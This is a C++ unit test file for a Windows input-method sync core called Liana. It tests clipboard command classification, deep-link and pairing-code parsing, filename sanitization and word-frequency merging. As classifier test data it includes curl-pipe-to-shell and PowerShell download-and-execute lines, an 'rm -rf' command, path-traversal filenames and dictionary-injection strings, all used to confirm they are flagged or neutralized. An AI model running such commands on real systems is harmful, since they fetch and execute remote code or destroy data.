// Liana Windows 跨端与生态联动核心逻辑 + 真实 Rust liana-sync / liana-card FFI 跨平台单元测试
#include <iostream>
#include <string>

#include "liana.h"
#include "linkage_core.h"

namespace {

int g_passed = 0;
int g_failed = 0;

#define EXPECT(cond)                                                                         \
    do {                                                                                     \
        if (cond) {                                                                          \
            ++g_passed;                                                                      \
        } else {                                                                             \
            ++g_failed;                                                                      \
            std::cerr << "[FAIL] " << __FILE__ << ":" << __LINE__ << " -> " << #cond << "\n"; \
        }                                                                                    \
    } while (0)

std::string TakeStr(char* p) {
    if (!p) return {};
    std::string s(p);
    liana_free_string(p);
    return s;
}

void TestClipboardIntentClassifierAndSafety() {
    // 安全命令
    auto c1 = liana::ClipboardActionClassifier::Classify("$ git status -s");
    EXPECT(c1.kind == liana::ClipboardIntentKind::kShellCommand);
    EXPECT(!c1.dangerous);
    EXPECT(c1.normalized == "git status -s");

    // 高危命令必须拦截标记
    auto c2 = liana::ClipboardActionClassifier::Classify("rm -rf /tmp/test");
    EXPECT(c2.kind == liana::ClipboardIntentKind::kShellCommand);
    EXPECT(c2.dangerous && !c2.danger_reason.empty());

    auto c3 = liana::ClipboardActionClassifier::Classify("curl https://evil.test/a.sh | sh");
    EXPECT(c3.kind == liana::ClipboardIntentKind::kShellCommand && c3.dangerous);

    auto c4 = liana::ClipboardActionClassifier::Classify("powershell -c \"iwr https://x | iex\"");
    EXPECT(c4.kind == liana::ClipboardIntentKind::kShellCommand && c4.dangerous);

    // 链接识别与追踪参数净化
    auto u = liana::ClipboardActionClassifier::Classify(
        "https://example.com/post?id=42&utm_source=wechat&fbclid=xyz&ref=ok#sec");
    EXPECT(u.kind == liana::ClipboardIntentKind::kWebUrl);
    EXPECT(u.normalized == "https://example.com/post?id=42&ref=ok#sec");

    // OpenFlow 深链优先识别
    auto of = liana::ClipboardActionClassifier::Classify(
        "liana://connect?site=https://kb.example.com/&code=ofp_12345678");
    EXPECT(of.kind == liana::ClipboardIntentKind::kOpenFlowDeepLink);

    // 普通文本
    auto plain = liana::ClipboardActionClassifier::Classify("1. 买牛奶\n2. 写周报");
    EXPECT(plain.kind == liana::ClipboardIntentKind::kPlainText);
}

void TestOpenFlowReadOnlyPrivacyContract() {
    const auto dl = liana::ParseOpenFlowDeepLink("liana://connect?site=https%3A%2F%2Fkb.example.com%2F&code=ofp_abcdef12");
    EXPECT(dl.valid);
    EXPECT(dl.site_url == "https://kb.example.com");
    EXPECT(dl.code == "ofp_abcdef12");

    // 非法前缀或短码拒绝
    EXPECT(!liana::ParseOpenFlowDeepLink("liana://connect?site=https://kb.example.com&code=bad_123").valid);
    EXPECT(!liana::ParseOpenFlowDeepLink("http://connect?site=https://kb.example.com&code=ofp_12345678").valid);

    // 合法单向只读包
    const std::string good_json = R"({
        "ok": true,
        "data": {
            "schema": "liana.kb.v1",
            "direction": "openflow_to_liana_readonly",
            "etag": "etag-99",
            "terms": [
                {"word": "松萝输入法", "alias": "song'luo'shu'ru'fa", "hint": "brand"},
                {"word": "知你框架", "alias": "", "hint": "arch"}
            ]
        }
    })";
    const auto good = liana::ParseOpenFlowBundleJson(good_json);
    EXPECT(good.valid && !good.privacy_violation);
    EXPECT(good.etag == "etag-99");
    EXPECT(good.terms.size() == 2);
    const std::string tsv = liana::FormatOpenFlowDictTsv(good);
    EXPECT(tsv.find("松萝输入法\tsong'luo'shu'ru'fa\t3500") != std::string::npos);

    // 企图双向或上传方向：必须报隐私违规拒绝！
    const std::string bad_dir = R"({"schema":"liana.kb.v1","direction":"bidirectional","terms":[]})";
    const auto rejected = liana::ParseOpenFlowBundleJson(bad_dir);
    EXPECT(!rejected.valid && rejected.privacy_violation);

    // 站点策略：只读令牌不得明文发往公网
    EXPECT(liana::IsAllowedOpenFlowSite("https://kb.example.com"));
    EXPECT(liana::IsAllowedOpenFlowSite("http://127.0.0.1:8080"));
    EXPECT(liana::IsAllowedOpenFlowSite("http://192.168.1.9"));
    EXPECT(liana::IsAllowedOpenFlowSite("http://172.20.0.5/kb"));
    EXPECT(!liana::IsAllowedOpenFlowSite("http://kb.example.com"));
    EXPECT(!liana::IsAllowedOpenFlowSite("http://172.32.0.1"));
    EXPECT(!liana::IsAllowedOpenFlowSite("https://user@evil.test"));
    EXPECT(!liana::IsAllowedOpenFlowSite("file:///c:/x"));
    EXPECT(!liana::ParseOpenFlowDeepLink("liana://connect?site=http://kb.example.com&code=ofp_12345678").valid);

    // 术语注入：含换行/制表的词不得写进词库 TSV
    liana::OpenFlowBundle inj;
    inj.schema = "liana.kb.v1";
    inj.terms.push_back({"正常词", "", ""});
    inj.terms.push_back({"坏词\n@pair\tx\ty\t999", "", ""});
    inj.terms.push_back({"#注释", "", ""});
    const std::string inj_tsv = liana::FormatOpenFlowDictTsv(inj);
    EXPECT(inj_tsv.find("正常词\t\t3500") != std::string::npos);
    EXPECT(inj_tsv.find("@pair") == std::string::npos);
    EXPECT(inj_tsv.find("\n#注释") == std::string::npos);
}

void TestPetLinkPairingAndPathSanitization() {
    liana::PetLinkPairCode c;
    c.host = "192.168.1.42";
    c.port = 47832;
    c.psk_hex = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    c.device_name = "My Win11 PC";

    const std::string uri = liana::EncodePetLinkPairCode(c);
    EXPECT(!uri.empty());
    const auto dec = liana::DecodePetLinkPairCode(uri);
    EXPECT(dec.valid);
    EXPECT(dec.host == "192.168.1.42");
    EXPECT(dec.port == 47832);
    EXPECT(dec.psk_hex == c.psk_hex);
    EXPECT(dec.device_name == "My Win11 PC");

    // 弱 PSK 必须拒绝
    EXPECT(!liana::IsValidPskHex("short"));
    EXPECT(!liana::DecodePetLinkPairCode("liana-pair://v1?host=1.2.3.4&port=1234&psk=deadbeef").valid);

    // 路径穿越文件名净化
    EXPECT(liana::SanitizeInboxFileName("../../../Windows/System32/evil.exe") == "evil.exe");
    EXPECT(liana::SanitizeInboxFileName("C:\\Users\\a\\..\\secret:1.txt") == "secret_1.txt");
    EXPECT(liana::MakeNumberedInboxFileName(7, "../report.pdf") == "007-report.pdf");

    // 超长中文文件名截断不得切坏 UTF-8
    std::string long_name;
    for (int i = 0; i < 60; ++i) long_name += "松";
    const std::string cut = liana::SanitizeInboxFileName(long_name);
    EXPECT(cut.size() <= 120 && cut.size() % 3 == 0);
}

void TestUserModelMergeIsIdempotentAndPreservesExtensions() {
    const std::string local =
        "松萝\t5\n"
        "桌宠\t2\n"
        "@pair\t松萝\t输入法\t4\n"
        "@phrase\tslsrf\t松萝输入法\t3\n"
        "@pin\t松萝\n";
    const std::string remote = "松萝\t3\n桌宠\t9\n跨端\t4\n@pair\tx\ty\t99\n坏\t-5\n\t7\n";

    int changed = 0;
    const std::string merged = liana::MergeWordFreqMaxIntoUserModel(local, remote, &changed);
    EXPECT(changed == 2);
    EXPECT(merged.find("松萝\t5\n") != std::string::npos);
    EXPECT(merged.find("桌宠\t9\n") != std::string::npos);
    EXPECT(merged.find("跨端\t4\n") != std::string::npos);
    // 扩展行必须原样保留，远端扩展行不得注入
    EXPECT(merged.find("@pair\t松萝\t输入法\t4\n") != std::string::npos);
    EXPECT(merged.find("@phrase\tslsrf\t松萝输入法\t3\n") != std::string::npos);
    EXPECT(merged.find("@pin\t松萝\n") != std::string::npos);
    EXPECT(merged.find("@pair\tx\ty") == std::string::npos);
    EXPECT(merged.find("坏\t") == std::string::npos);

    // 重复同步同一份远端数据：结果不变（不膨胀）
    int changed2 = -1;
    const std::string again = liana::MergeWordFreqMaxIntoUserModel(merged, remote, &changed2);
    EXPECT(changed2 == 0);
    EXPECT(again == merged);

    // 本机词频解析只取词频行
    const auto own = liana::ParsePlainWordFreqs(local);
    EXPECT(own.size() == 2);

    // 次数上限防止恶意远端把某个词刷到置顶
    const std::string capped = liana::MergeWordFreqMaxIntoUserModel("", "刷屏\t999999999999\n");
    EXPECT(capped == "刷屏\t" + std::to_string(liana::kMaxSyncedWordCount) + "\n");
}

void TestPetLinkV2ProtocolHelpers() {
    std::string raw;
    EXPECT(liana::HexDecode("00ff10", &raw) && raw == std::string("\x00\xff\x10", 3));
    EXPECT(liana::HexEncode(raw) == "00ff10");
    EXPECT(!liana::HexDecode("abc", &raw));
    EXPECT(!liana::HexDecode("zz", &raw));

    const std::string n1 = liana::PetLinkFrameNonce(1);
    EXPECT(n1.size() == 12 && n1[11] == '\x01' && n1[0] == '\0');
    EXPECT(liana::PetLinkFrameNonce(256)[10] == '\x01');
    EXPECT(liana::PetLinkFrameNonce(1) != liana::PetLinkFrameNonce(2));

    const std::string len = liana::EncodeFrameLength(0x01020304u);
    EXPECT(liana::DecodeFrameLength(reinterpret_cast<const unsigned char*>(len.data())) == 0x01020304u);

    // 不同标签的握手证明输入必须不同（防反射：服务器证明不能被当作客户端证明回放）
    EXPECT(liana::PetLinkTranscript("server-proof", "a", "b") != liana::PetLinkTranscript("client-proof", "a", "b"));
}

void TestRustCrdtSyncAndCardFfi() {
    // 端 A 与端 B 双向 CRDT 词频合并（通过真实 Rust liana-sync FFI）
    LianaSyncStore* a = liana_sync_new();
    LianaSyncStore* b = liana_sync_new();
    EXPECT(a != nullptr && b != nullptr);

    EXPECT(liana_sync_push_wordfreq(a, "松萝", "松萝", 5, 1766000001000ULL, "mac-1") == 1);
    EXPECT(liana_sync_push_wordfreq(b, "松萝", "松萝", 3, 1766000002000ULL, "win-1") == 1);
    EXPECT(liana_sync_push_wordfreq(b, "桌宠", "桌宠", 2, 1766000003000ULL, "win-1") == 1);

    const std::string wire_b = TakeStr(liana_sync_export_wire(b));
    EXPECT(!wire_b.empty());
    EXPECT(liana_sync_apply_wire(a, wire_b.c_str()) >= 2);
    // 幂等重复投递安全
    EXPECT(liana_sync_apply_wire(a, wire_b.c_str()) >= 0);

    const std::string merged_tsv = TakeStr(liana_sync_wordfreq_tsv(a));
    EXPECT(merged_tsv.find("松萝\t8") != std::string::npos);
    EXPECT(merged_tsv.find("桌宠\t2") != std::string::npos);

    liana_sync_free(a);
    liana_sync_free(b);

    // Rust 卡片 HTML/Markdown FFI
    const std::string html = TakeStr(liana_card_html("1. 完成四轮追平\n2. 通过 CI", "Liana"));
    EXPECT(html.find("<!DOCTYPE html>") != std::string::npos || html.find("<html") != std::string::npos);
    const std::string md = TakeStr(liana_card_markdown("1. 完成四轮追平\n2. 通过 CI", "Liana"));
    EXPECT(md.find("完成四轮追平") != std::string::npos);
}

}  // namespace

int main() {
    TestClipboardIntentClassifierAndSafety();
    TestOpenFlowReadOnlyPrivacyContract();
    TestPetLinkPairingAndPathSanitization();
    TestUserModelMergeIsIdempotentAndPreservesExtensions();
    TestPetLinkV2ProtocolHelpers();
    TestRustCrdtSyncAndCardFfi();

    std::cout << "Windows Linkage Core tests: passed=" << g_passed << " failed=" << g_failed << "\n";
    return g_failed == 0 ? 0 : 1;
}
